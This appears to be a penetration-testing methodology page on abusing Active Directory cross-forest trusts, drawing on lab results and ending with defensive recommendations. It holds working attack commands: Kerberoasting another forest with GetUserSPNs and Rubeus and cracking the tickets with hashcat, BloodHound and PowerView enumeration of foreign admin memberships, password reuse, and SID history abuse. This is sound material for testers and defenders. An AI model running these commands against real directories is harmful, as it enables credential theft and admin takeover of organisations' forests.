---
layout: book
title: "Cross-Forest Trust Abuse"
subtitle: "Kerberoast across forests, find foreign admins, and reuse SID history across a trust"
permalink: /methodology/ad-enumeration/cross-forest-trusts/
---

A forest trust connects two separate forests. Kerberos authentication can cross it when the trust allows it, and that opens three routes: Kerberoasting accounts in the other forest, using foreign group memberships, and abusing SID history after a migration. Each route depends on the trust type and on whether SID filtering is on.

## Cross-forest Kerberoasting

Kerberoasting works across a trust if Kerberos authentication is permitted. You need credentials for a user who can authenticate into the other forest, then you add `-target-domain` to the command:

```bash
GetUserSPNs.py -target-domain PARTNER.LOCAL CORP.LOCAL/USER_B
```

Add `-request` to get the tickets, and `-outputfile` to save them for cracking:

```bash
GetUserSPNs.py -request -target-domain PARTNER.LOCAL CORP.LOCAL/USER_B -outputfile partner_tickets
```

Crack with hashcat mode `13100`.

The same from Windows, with PowerView to find the SPNs and Rubeus to request the ticket:

```powershell
Get-DomainUser -SPN -Domain PARTNER.LOCAL | select SamAccountName
Get-DomainUser -Domain PARTNER.LOCAL -Identity svc_mssql | select samaccountname,memberof
.\Rubeus.exe kerberoast /domain:PARTNER.LOCAL /user:svc_mssql /nowrap
```

In one lab, the `svc_mssql` account in the partner forest was a member of that forest's Domain Admins. Cracking its ticket gave admin in the partner forest.

## Foreign group membership with BloodHound

Only domain local groups accept security principals from outside their forest. In a two-way forest trust, a highly privileged user from one domain can be a member of a built-in admin group in the other.

Collect BloodHound data from each domain separately. Use the first domain's DC as the resolver, then repeat for the second domain:

```bash
bloodhound-python -d CORP.LOCAL -dc DC01.CORP.LOCAL -c All -u USER_A -p PASS
zip -r corp_bh.zip *.json
bloodhound-python -d PARTNER.LOCAL -dc DC03.PARTNER.LOCAL -c All -u USER_A@CORP.LOCAL -p PASS
```

Load all the JSON files into one BloodHound session, then run **Users with Foreign Domain Group Membership**. In the lab, the built-in Administrator of the first domain was a member of the built-in Administrators group of the second.

bloodhound-python needs a domain name and a nameserver that resolves it. Add the domain and the DC to `/etc/resolv.conf` if the name does not resolve from your host.

## Foreign membership with PowerView

```powershell
Get-DomainForeignGroupMember -Domain PARTNER.LOCAL
```

Each result shows the group, the member's SID, and the domain the member comes from. Convert a SID to a name:

```powershell
Convert-SidToName S-1-5-21-DOMAIN-SID-500
```

RID 500 is the built-in Administrator of the source domain. In the lab, this was how the Administrator from the first forest turned up in the Administrators group of the partner forest.

Verify the access:

```powershell
Enter-PSSession -ComputerName DC03.PARTNER.LOCAL -Credential CORP\administrator
whoami
```

## Password reuse across forests

If you take over one forest and get a cleartext password or NT hash for an admin account, check whether a same-named account in the other forest uses the same password. Admin accounts with the same name in two forests often share passwords.

## SID history abuse across forests

When a user is migrated from one forest to another, Windows can copy their old SID into the new account's SID history. If SID filtering is not enabled on the trust, a SID from the other forest in SID history is added to the user's token when they authenticate across the trust. An account that carries the SID of an admin from the source forest then gets that admin's rights in the target forest.

In the lab, a user from `CORP.LOCAL` was migrated to a domain in another forest. SID filtering was not enabled at migration time, so the user kept admin rights in the parent domain while a member of the second forest.

Check whether SID filtering is enabled on a trust:

```powershell
netdom trust CORP.LOCAL /domain:PARTNER.LOCAL /quarantine
```

With quarantine enabled, SIDs from the other forest are filtered out. Check the output against your scope before you draw a conclusion, because the setting varies between trust types.

## Defensive notes

- Enable SID filtering (quarantine) on every external and forest trust, unless a documented migration needs it.
- Enable selective authentication, so trusted users can only reach the resources they need.
- Remove foreign admin accounts from local admin groups.
- Require a unique password for each admin account in each forest.
- Review the group memberships of every forest after a trust is created or changed.
